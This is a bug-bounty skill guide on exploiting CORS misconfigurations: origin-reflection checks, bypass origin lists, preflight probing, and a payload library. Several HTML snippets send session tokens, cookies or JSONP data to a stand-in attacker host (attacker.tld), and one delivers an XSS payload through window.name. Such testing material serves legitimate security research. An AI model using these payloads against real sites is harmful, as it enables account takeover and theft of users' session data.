---
name: bb-cors-misconfig
description: "Cross-origin sharing: reflected/wildcard origins, credentialed CORS reads."
---

# CORS Misconfiguration — Bug Bounty Skill

## Overview

Cross-Origin Resource Sharing is a browser mechanism that lets a server selectively relax the
Same-Origin Policy, which by default prevents `evil.com` from reading a response fetched from
`bank.com`. The server signals permission with an `Access-Control-Allow-Origin` (ACAO) response
header, echoing or listing origins it trusts. The vulnerability is when a server grants that
permission to an origin it should not — including the attacker's.

**The rule that separates a real finding from a report that gets closed:**

> A reflected origin is only a genuine, high-value bug when `Access-Control-Allow-Credentials: true`
> is **also** present.

`Access-Control-Allow-Origin: *` on its own cannot be combined with credentials — the browser
forbids it — so a bare wildcard on a public endpoint usually exposes nothing private. The dangerous
combination is a **reflected or attacker-controlled origin together with
`Access-Control-Allow-Credentials: true`**, because that instructs the victim's browser to let
`evil.com` read a response that carries the victim's authenticated session.

The second half of the same rule: **CORS does not make the request happen — it makes the response
readable.** Without CORS, a cross-site request still fires and still sends cookies; the attacker just
cannot read the answer. With a credentialed CORS misconfiguration, the attacker reads it. That is why
CORS is a *confidentiality* bug, and why the sensitive endpoint matters far more than the header.

Where the value is:

- Any authenticated API endpoint that returns secrets, PII, tokens, or internal data — and reflects
  the origin.
- Endpoints that return credentials directly: session endpoints, token-refresh endpoints, `/me`,
  `/api/auth/session`, configuration or bootstrap endpoints.
- Combined with a weak `Referer` check, which turns a "not directly browser-exploitable" CORS
  misconfiguration into a fully exploitable one.
- Preflight (`OPTIONS`) responses that leak more than headers.

## Techniques & Methodology

### 1. Read the headers before you write anything

**Test every endpoint, not one.** This is the most common way a CORS finding is missed: the policy is
frequently applied per-route or per-controller, so `/api/me` may be strict while `/api/v2/internal/user`
reflects anything. Sweep the whole surface rather than probing the endpoint you happened to be on:

```bash
while read url; do
  curl -s -D - -o /dev/null "$url" -H "Origin: https://evil.com" | grep -i "access-control"
done < urls.txt
```

Send an authenticated request with your own `Origin` and inspect what comes back. The useful one-liner:

```bash
curl -s -i -H "Origin: https://evil.com" "$API/api/me" | grep -i "access-control"
```

Interpret what you see:

- `Access-Control-Allow-Origin: https://evil.com` **and**
  `Access-Control-Allow-Credentials: true` → the real bug. The server just told the browser to let
  your site read this user's private response.
- `Access-Control-Allow-Origin: *` with no credentials → almost always not exploitable for private
  data. Do not report the star.
- `Access-Control-Allow-Origin: null` **with** `Access-Control-Allow-Credentials: true` → a real bug;
  `null` is not a safe allow-list entry, and it is reachable from a sandboxed iframe or a `data:`
  URL.
- `Access-Control-Allow-Origin` equal to your origin **without** credentials → readable, but only
  public data. Judge it by what the endpoint returns.

### 2. Test the origin-trust logic, not just "evil.com"

The server's check is the real target. Probe the shapes a naive validator gets wrong:

- **Prefix/suffix matching**: if the allow-list entry is `trusted.com`, try
  `https://trusted.com.evil.com` and `https://evil-trusted.com`.
- **Substring matching**: `https://evil.com/?trusted.com`, `https://trusted.com@evil.com`.
- **Wildcard subdomains**: `https://anything.trusted.com` — and note whether a *subdomain takeover*
  on any of those names would then grant credentialed read.
- **Case and scheme**: `https://Trusted.com`, `http://trusted.com` against an HTTPS-only allow-list.
- **Trailing dot / port**: `https://trusted.com:8080`, `https://trusted.com.`.
- **Regex anchoring**: if the pattern is `trusted\.com` unanchored, `evil-trusted.com` and
  `trusted.com.evil.com` both match.

### 3. Use the preflight to see the whole policy

Before a risky request (`PUT` with a JSON body and cookies), the browser sends an `OPTIONS`
preflight. Its response describes the full policy and is often more revealing than the simple
request:

```bash
curl -s -i -X OPTIONS "$API/api/endpoint" \
  -H "Origin: https://evil.com" \
  -H "Access-Control-Request-Method: PUT" \
  -H "Access-Control-Request-Headers: authorization,content-type"
```

Red flags in the answer: your evil origin reflected, `Access-Control-Allow-Credentials: true`,
`Access-Control-Allow-Methods` including `PUT`/`DELETE`, and `Access-Control-Allow-Headers` echoing
`authorization`. That is a server rolling out the red carpet for cross-site, credentialed, *write*
requests.

**Watch for a preflight body leak.** A verified case: while a CSRF attempt failed, the `OPTIONS`
response returned an extensive JSON schema exposing the backend model's internal structure — more
than the standard CORS headers should reveal. Treat a talkative preflight as information disclosure
in its own right.

### 4. Find the sensitive endpoint that makes it matter

A CORS misconfiguration is only as severe as the data the affected endpoint returns. Hunt for the
endpoint that hands back credentials:

- `/api/auth/session`, `/api/me`, `/api/user`, `/api/profile`.
- Token refresh and token-exchange endpoints.
- Bootstrap/config endpoints that inline an access token for the SPA.
- Any endpoint whose response contains `token`, `accessToken`, `refreshToken`, `apiKey`, or an
  identity assertion.

A verified escalation path: a routine CORS misconfiguration on a financial platform became full
account takeover once the researcher found `/api/auth/session`, which returned the current user's
access token. A reflected origin plus credentials on *that* endpoint is a one-click ATO.

### 5. Build the cross-origin exploit that actually reads

The PoC must use `credentials: 'include'` and actually read the body:

```html
<script>
fetch('https://target.tld/api/auth/session', {
  method: 'GET',
  credentials: 'include'
})
.then(r => r.text())
.then(t => {
  // exfiltrate the victim's token/data
  new Image().src = 'https://attacker.tld/collect?d=' + encodeURIComponent(t);
});
</script>
```

Host it on a different origin, open it in a browser where the victim is logged in, and confirm the
data arrives. `curl` proves the server is misconfigured; a browser proves the exploit.

### 6. When the browser will not cooperate, look for the Referer weakness

A verified case: origin reflection was present but direct browser exploitation was inconsistent, and
the application also had weak `Referer` validation. Combining the two made the misconfiguration fully
exploitable from an attacker-controlled site. If a Referer/Origin check is the thing standing between
you and a working exploit, test whether it can be satisfied by a URL you can host, or suppressed.

### 7. Test the localhost and dev-origin allowances

`Access-Control-Allow-Origin: http://localhost` or `file://` origins are common dev leftovers with
real impact: a malicious local application or script can reach the site's authenticated APIs. Test
`Origin: http://localhost`, `Origin: http://127.0.0.1`, and `Origin: file://` against production.

### 8. Remember the adjacent cross-origin primitives

- **`window.name` survives cross-origin navigation** and is not governed by SOP. It belongs to the
  tab, not the document, so a payload placed in `window.name` on the attacker's page is still there
  after redirecting the victim to the target — never appearing in the URL, never inspected by a WAF.
  A verified chain used this to deliver a DOM XSS payload past an Akamai rule. If a sink exists,
  `window.name` is a smuggling channel to it.
- **JSONP** is the legacy exception to SOP. Any endpoint still supporting a `callback` parameter is a
  cross-origin read primitive with no CORS policy involved.
- **Missing or permissive `Cross-Origin-Opener-Policy`** can let an attacker escape same-origin
  isolation for cross-origin leaks and window mischief.

## Payload / Script Library

Header inspection, the fastest triage:

```bash
curl -s -i -H "Origin: https://evil.com" "$API/api/me" | grep -i "access-control"
```

Full preflight probe:

```bash
curl -s -i -X OPTIONS "$API/api/endpoint" \
  -H "Origin: https://evil.com" \
  -H "Access-Control-Request-Method: PUT" \
  -H "Access-Control-Request-Headers: authorization,content-type"
```

Origin-trust bypass candidates to try in turn:

```
https://evil.com
https://trusted.com.evil.com
https://evil-trusted.com
https://trusted.com@evil.com
https://anything.trusted.com
https://Trusted.com
http://trusted.com
https://trusted.com:8080
https://trusted.com.
null
http://localhost
file://
```

Credentialed cross-origin read PoC:

```html
<script>
fetch('https://target.tld/api/auth/session', {
  method: 'GET',
  credentials: 'include'
})
.then(r => r.text())
.then(t => {
  new Image().src = 'https://attacker.tld/collect?d=' + encodeURIComponent(t);
});
</script>
```

`window.name` cross-origin smuggling (payload outlives the navigation and never touches the URL):

```html
<script>
  window.name = "<img src=x onerror=fetch('https://attacker.tld/?c='+document.cookie)>";
  location = 'https://target.tld/error?msg=harmless-dispatcher';
</script>
```

JSONP cross-origin read:

```html
<script>
function cb(data) { new Image().src = 'https://attacker.tld/collect?d=' + encodeURIComponent(JSON.stringify(data)); }
</script>
<script src="https://target.tld/api/user?callback=cb"></script>
```

The response shape that confirms a real bug:

```http
HTTP/2 200 OK
Content-Type: application/json
Access-Control-Allow-Origin: https://evil.com
Access-Control-Allow-Credentials: true
Access-Control-Expose-Headers: *
```

## Tools

- **`curl -i`** — the whole game for CORS is headers, and `curl` shows them plainly. Filter with
  `grep -i access-control` for one clean block of the only lines that matter.
- **Browser DevTools (Network tab)** — shows the preflight, the actual response, and — crucially —
  whether the browser *blocked* the read, which `curl` cannot tell you.
- **Burp Suite** — Repeater for crafting `Origin` variants against many endpoints quickly; Intruder to
  sweep an endpoint list with a fixed evil `Origin`.
- **Two browsers / profiles** — one for the victim session, one to host and open the PoC from a
  different origin.
- **A public host for the PoC** — the PoC must be served from a *different* origin or it proves
  nothing.
- **PortSwigger Web Security Academy CORS labs** — the safe, definitive place to build the mental
  model before testing a live target.

## Testing Checklist

- [ ] Send an authenticated request with `Origin: https://evil.com` and read every `access-control-*`
      header.
- [ ] **Sweep every endpoint**, not one — the policy is often applied per route.
- [ ] Confirm whether `Access-Control-Allow-Credentials: true` accompanies the reflected origin.
- [ ] Identify what the affected endpoint actually returns — is it sensitive?
- [ ] Hunt specifically for token/session/bootstrap endpoints with the same misconfiguration.
- [ ] Test the full origin-bypass set: prefix, suffix, substring, `@`, wildcard subdomain, case,
      scheme, trailing dot, port.
- [ ] Test `Origin: null` and `Origin: file://` against production.
- [ ] Test `Origin: http://localhost` and `127.0.0.1`.
- [ ] Send a real `OPTIONS` preflight and inspect methods, headers and any leaked body.
- [ ] Check whether a `Referer`/`Origin` validation can be satisfied or suppressed to enable the
      exploit.
- [ ] Build a `credentials: 'include'` PoC, host it cross-origin, and confirm the data is read in a
      browser.
- [ ] Check for JSONP (`callback=`) endpoints as a legacy cross-origin read.
- [ ] Check `Cross-Origin-Opener-Policy` for missing/permissive values.
- [ ] Note in the report whether the header is merely reflected (misconfiguration) or the read is
      demonstrated (exploit).

## Notes & Edge Cases

- **A reflected origin without credentials is usually not a bug.** The browser will not expose
  credentialed data, so the write-up is a configuration note at best. Report the combination, not
  the reflection.
- **The wildcard is almost always fine.** A plain `Access-Control-Allow-Origin: *` cannot be combined
  with credentials, so browsers refuse the dangerous pairing. Only escalate a wildcard when the
  endpoint is genuinely public-data-irrelevant or when the credentials header is also present in a
  form the browser will honour.
- **`curl` and browsers disagree, and the browser wins.** `curl` shows you the server *is*
  misconfigured; it does not show that a browser will read the response. CORS is a browser rule. Say
  that honestly in the report — present the headers as proof of misconfiguration, and the
  cross-origin browser read as proof of impact.
- **A misconfiguration on an endpoint that returns nothing sensitive is low severity.** Judge by data,
  not by header. Find the endpoint that returns a token.
- **`null` origin deserves care.** It is reachable from a sandboxed iframe, a `data:` URL, and some
  redirect chains, but not always from a plain page. Confirm a reachable path before claiming impact.
- **Subdomain trust plus subdomain takeover is a chained high.** If any `*.trusted.com` is trusted and
  one of them is claimable, the CORS policy becomes an attacker-origin policy. Check the wildcard
  against your takeover inventory.
- **Credential exposure and credential *power* are different.** Reading a token is the finding; using
  a token with `authority: "permissive"` or excessive scope is what makes it critical. Decode what you
  exfiltrate and show what it can do.
- **The preflight may reveal more than CORS.** A schema dump or model description in an `OPTIONS`
  response is information disclosure regardless of whether the CORS policy is exploitable.
- **`Access-Control-Expose-Headers: *` widens the read.** It lets the attacker's script see custom
  headers that would otherwise be hidden, occasionally including tokens or internal identifiers.
- **Do not confuse CORS with CSRF.** CORS failures do not stop a request from being *sent*; they only
  stop the response being *read*. A server with a strict CORS policy can still be CSRF-vulnerable, and
  a server with a permissive CORS policy may have no CSRF issue at all. Test them separately.
- **`Vary: Origin` is a correctness sign, not a security one.** Its presence means the response is
  cached per origin; its absence alongside a reflected origin can additionally create a
  cache-poisoning angle worth checking.
